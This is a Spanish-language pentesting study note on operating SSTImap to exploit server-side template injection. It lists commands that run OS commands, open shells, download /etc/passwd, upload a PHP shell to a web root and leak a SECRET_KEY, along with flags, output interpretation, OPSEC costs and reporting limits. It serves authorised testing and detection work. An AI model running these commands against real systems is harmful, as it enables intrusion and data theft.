---
tags:
  - Web/Red-Team
  - Server-Side/SSTI
  - Pentesting/Explotacion
  - Tipo/Arsenal
Descripción: "Los flags que resuelven los casos reales —petición cruda, motor forzado, proxy— y el límite exacto donde hay que seguir a mano"
Fecha de actualización: 2026-12-27
Nota previa: "[[00 - Introducción a SSTImap]]"
Nota siguiente: ""
Area: "[[SSTImap.base|SSTImap]]"
---

La [[00 - Introducción a SSTImap|nota anterior]] cubre qué es y por qué su bloque `Capabilities` vale la pena. Esta, cómo operarlo.

# Los comandos

```shell-session
$ sstimap -u 'http://target/index.php?name=test'        # detectar e identificar
$ sstimap -u 'http://t/?name=x' --os-cmd 'id'           # un comando del SO
$ sstimap -u 'http://t/?name=x' --os-shell              # shell del SO
$ sstimap -u 'http://t/?name=x' --eval-shell            # shell en el lenguaje del motor
$ sstimap -u 'http://t/?name=x' -D '/etc/passwd' ./pw   # descargar un fichero
$ sstimap -u 'http://t/?name=x' -U ./shell.php '/var/www/html/s.php'   # subir
$ sstimap -u 'http://target/' --crawl 2 -f              # crawl + formularios
```

> [!important]+ `--eval-shell` frente a `--os-shell`: no son lo mismo
> `--os-shell` ejecuta **comandos del sistema operativo**; `--eval-shell` ejecuta **código en el lenguaje del motor** (Python en Jinja2, PHP en Twig, JS en Nunjucks). <mark style="background: #FFB86CA6;">Cuando `Capabilities` dice `Code evaluation: ok` pero no `Shell command execution`, la segunda es tu única vía</mark> — y suele bastar: desde Python o PHP se llega al sistema por otros caminos.
>
> Para un informe, la distinción importa: «ejecución de código en el contexto de la aplicación» y «ejecución de comandos del SO» son dos severidades distintas, y conviene reportar la que de verdad demostraste.

# Los flags que resuelven los casos reales

| Flag | Cuándo es el que lo desbloquea |
| - | - |
| **`-r FICHERO`** | <mark style="background: #FFB86CA6;">Petición cruda de Burp</mark>: la vía correcta para APIs con JSON anidado, sesión y CSRF |
| **`-e MOTOR`** | Forzar el motor cuando ya lo identificaste a mano y la detección automática falla |
| `-p PARÁMETRO` | Acotar a un parámetro: menos ruido |
| `-H` / `-c` | Cabeceras y cookies para endpoints autenticados |
| `-m MÉTODO`, `-d DATOS` | POST y cuerpo |
| `-f` | Rellena y envía los formularios que encuentre |
| `--crawl N` | Rastrea el sitio |
| `-l NIVEL` | Sube la agresividad de las sondas, y el ruido con ella |
| **`--proxy`** | <mark style="background: #8000E1A6;">Por Burp: ver el gadget que genera</mark> |
| `-i` | Modo interactivo |

> [!success]+ Los tres usos que cambian el resultado
> **`-r peticion.txt`.** Guardas la petición desde Burp tal cual y te ahorras escapar comillas en `-d`. Contra una API real es la diferencia entre que funcione y que no.
>
> **`-e Jinja2` cuando la detección falla pero tú ya sabes el motor.** Si el árbol de `{{7*'7'}}` de la [[01 - Identificación de SSTI|nota 01]] te dio Jinja2 y SSTImap no lo detecta, forzar el perfil a menudo lo desbloquea: el problema está en sus sondas de identificación, no en la explotación.
>
> **`--proxy http://127.0.0.1:8080` siempre.** Ver en Repeater qué gadget concreto usó para ese motor te deja el `payload` manual listo y **ya validado contra el objetivo**, para cuando aparezca un filtro y la herramienta se atasque. Es, de largo, el flag que más tiempo ahorra.

# Leer la salida

```text
[+] SSTImap identified the following injection point:
  Query parameter: name
  Engine: Twig
  Injection: *
  Context: text
  OS: Linux
  Technique: render
  Capabilities:
    Shell command execution: ok
    Bind and reverse shell: ok
    File write: ok
    File read: ok
    Code evaluation: ok, php code
```

| Campo | Qué te dice |
| - | - |
| `Engine` | El catálogo de `payloads` que aplica |
| `Context` | Dónde aterriza la entrada: `text`, `code`… |
| `Technique` | `render` (se evalúa al renderizar) o `blind` |
| `OS` | Linux o Windows: cambia el comando de la PoC |
| `Capabilities` | <mark style="background: #FFB86CA6;">El techo, y lo que va en el informe</mark> |

<mark style="background: #FF5582A6;">`Technique: blind` es la bandera roja</mark>: significa que no hay reflejo y la extracción va por oráculo, lenta y a muchas peticiones. Si sale eso, replantea si necesitas extraer o te basta con demostrar la ejecución.

# El límite, y qué hacer al llegar

```text
¿SSTImap detecta?
├── Sí, con Capabilities  → extrae lo mínimo para la PoC y para.
├── Sí, pero no explota   → hay filtro o sandbox.
│                           → --proxy para ver su gadget, y seguir a mano
│                             con las técnicas de la nota 04.
└── No detecta
    ├── ¿Confirmaste {{7*7}} a mano?  → No: hazlo primero.
    │                                   Sí: prueba -e <motor>.
    ├── ¿Es una API con JSON?          → -r peticion.txt
    └── ¿Filtro de caracteres?         → a mano; aquí no llega.
```

> [!warning]+ Un «no detectado» no es un «no vulnerable»
> Las sondas de SSTImap usan los `payloads` canónicos —`{{7*7}}`, `${7*7}`—, que son exactamente los que un filtro de aplicación bloquea y los que un WAF tiene catalogados. <mark style="background: #8000E1A6;">Un objetivo con SSTI real y un filtro trivial le dará negativo</mark>. La confirmación manual va antes, siempre: `{{7*7}}` son siete bytes y una petición.

# OPSEC

| Acción | Coste |
| - | - |
| Detección (`-u` sin más) | Decenas de peticiones; algunas generan **excepción del motor** en el log |
| `-l` alto o `--crawl` | Cientos de peticiones y de excepciones |
| `--os-cmd 'id'` | Un `execve` hijo del servidor web → <mark style="background: #FF5582A6;">capa de EDR</mark> |
| `--os-shell` | Lo anterior, sostenido |
| `-U` (subir fichero) | <mark style="background: #FF5582A6;">Artefacto permanente</mark> en el servidor del cliente |

> [!danger]+ Las sondas dejan excepciones, y las excepciones son la detección
> Cada sonda que rompe la sintaxis de la plantilla escribe una `TemplateSyntaxError` —con el `payload` dentro— en el log de errores o en el APM del cliente. <mark style="background: #FF5582A6;">Es justo la señal sobre la que se construye la detección de SSTI</mark> ([[09 - Detección y telemetría de SSTI|nota 09]]). Una pasada de SSTImap contra un sitio entero es un pico de excepciones imposible de confundir con otra cosa.
>
> Y `-U` escribe en el servidor: si lo usas, borra el fichero y decláralo en el informe con su ruta y su hash.

> [!important]+ Para el informe, extrae lo mínimo
> `Capabilities` más una PoC de ejecución (`id`) prueban la clase RCE sin tocar datos. <mark style="background: #FFB86CA6;">`-D` sobre ficheros de la aplicación y `--os-shell` son pasos que casi ningún programa de bug bounty autoriza</mark>, y el hallazgo no gana severidad por ellos. La fuga de `SECRET_KEY` vía `{{ config.items() }}` da más impacto con menos ruido.

> [!info]+ Fuentes
> Comandos, flags y formato de salida: [repositorio y README de SSTImap](https://github.com/vladko312/SSTImap), consultado 2026-12-27 · release v1.4 verificada contra la [API de GitHub](https://api.github.com/repos/vladko312/SSTImap).
